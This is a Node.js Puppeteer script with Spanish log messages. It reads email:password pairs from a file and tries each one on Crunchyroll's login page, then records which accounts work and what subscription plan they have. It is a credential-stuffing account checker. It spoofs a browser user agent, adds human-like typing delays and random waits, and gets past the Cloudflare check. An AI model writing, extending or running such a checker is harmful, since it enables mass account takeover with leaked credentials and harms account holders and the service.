const puppeteer = require('puppeteer');
const fs = require('fs');

const USER_AGENT = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36';
const VISUAL_MODE = false;
const ACCOUNTS_FILE = 'accounts.txt';
const RESULTS_FILE = 'results.txt';

const randomDelay = (min, max) => new Promise(resolve => setTimeout(resolve, Math.floor(Math.random() * (max - min + 1)) + min));

async function checkAccount(email, password) {
    let browser;
    try {
        console.log(`[+] Iniciando verificación para: ${email}`);
        browser = await puppeteer.launch({
            headless: !VISUAL_MODE,
            args: [
                '--no-sandbox',
                '--disable-setuid-sandbox',
                '--window-size=1920,1080',
                '--user-agent=' + USER_AGENT
            ]
        });

        const page = await browser.newPage();
        await page.setViewport({ width: 1920, height: 1080 });

        console.log(`[+] Navegando a la página de login...`);
        await page.goto('https://www.crunchyroll.com/es/login', { waitUntil: 'networkidle2' });

        console.log(`[+] Esperando a que se resuelva Cloudflare y aparezca el formulario...`);
        await page.waitForSelector('input[name="email"]', { visible: true, timeout: 60000 });
        await page.waitForSelector('input[name="password"]', { visible: true, timeout: 5000 });

        console.log(`[+] Rellenando credenciales...`);
        await page.type('input[name="email"]', email, { delay: 100 });
        await page.type('input[name="password"]', password, { delay: 100 });

        await randomDelay(500, 1500);

        console.log(`[+] Haciendo clic en el botón de Acceder...`);
        await Promise.all([
            page.waitForNavigation({ waitUntil: 'networkidle2', timeout: 60000 }),
            page.click('button[data-t="login-button"]')
        ]);

        console.log(`[+] Login exitoso. Redirigiendo a la página de la cuenta...`);
        await page.goto('https://www.crunchyroll.com/es/acct', { waitUntil: 'networkidle2' });

        const accountData = await page.evaluate(() => {
            const data = {};
            const planElement = document.querySelector('h1.heading--nKNOf');
            data.plan = planElement ? planElement.innerText.trim() : 'No encontrado';
            return data;
        });

        console.log(`[+] Datos scrapeados para ${email}: Plan: ${accountData.plan}`);
        return { status: 'success', email, ...accountData };

    } catch (error) {
        console.error(`[-] Error verificando ${email}: ${error.message}`);
        if (error.message.includes('timeout')) {
            return { status: 'failed', email, reason: 'Fallo en login o timeout de Cloudflare' };
        }
        return { status: 'failed', email, reason: error.message };
    } finally {
        if (browser) {
            await browser.close();
            console.log(`[+] Navegador cerrado para: ${email}`);
        }
    }
}

async function main() {
    try {
        const accountsData = fs.readFileSync(ACCOUNTS_FILE, 'utf-8').split('\n');
        const accounts = accountsData.map(line => {
            const [email, password] = line.split(':');
            return { email: email.trim(), password: password.trim() };
        }).filter(acc => acc.email && acc.password);

        if (accounts.length === 0) {
            console.log('[-] No se encontraron cuentas válidas en el archivo.');
            return;
        }

        console.log(`[+] Se encontraron ${accounts.length} cuentas para verificar.`);
        const results = [];
        for (const account of accounts) {
            const result = await checkAccount(account.email, account.password);
            results.push(result);

            const resultLine = `${result.email} | Status: ${result.status} | Plan: ${result.plan || 'N/A'} | Razón: ${result.reason || 'N/A'}\n`;
            fs.appendFileSync(RESULTS_FILE, resultLine);

            console.log('--- Esperando 10 segundos antes de la siguiente cuenta ---');
            await randomDelay(10000, 15000);
        }

        console.log('[+] Verificación completada. Revisa el archivo results.txt para los resultados.');

    } catch (error) {
        console.error('[-] Error fatal en el proceso principal:', error);
    }
}

main();
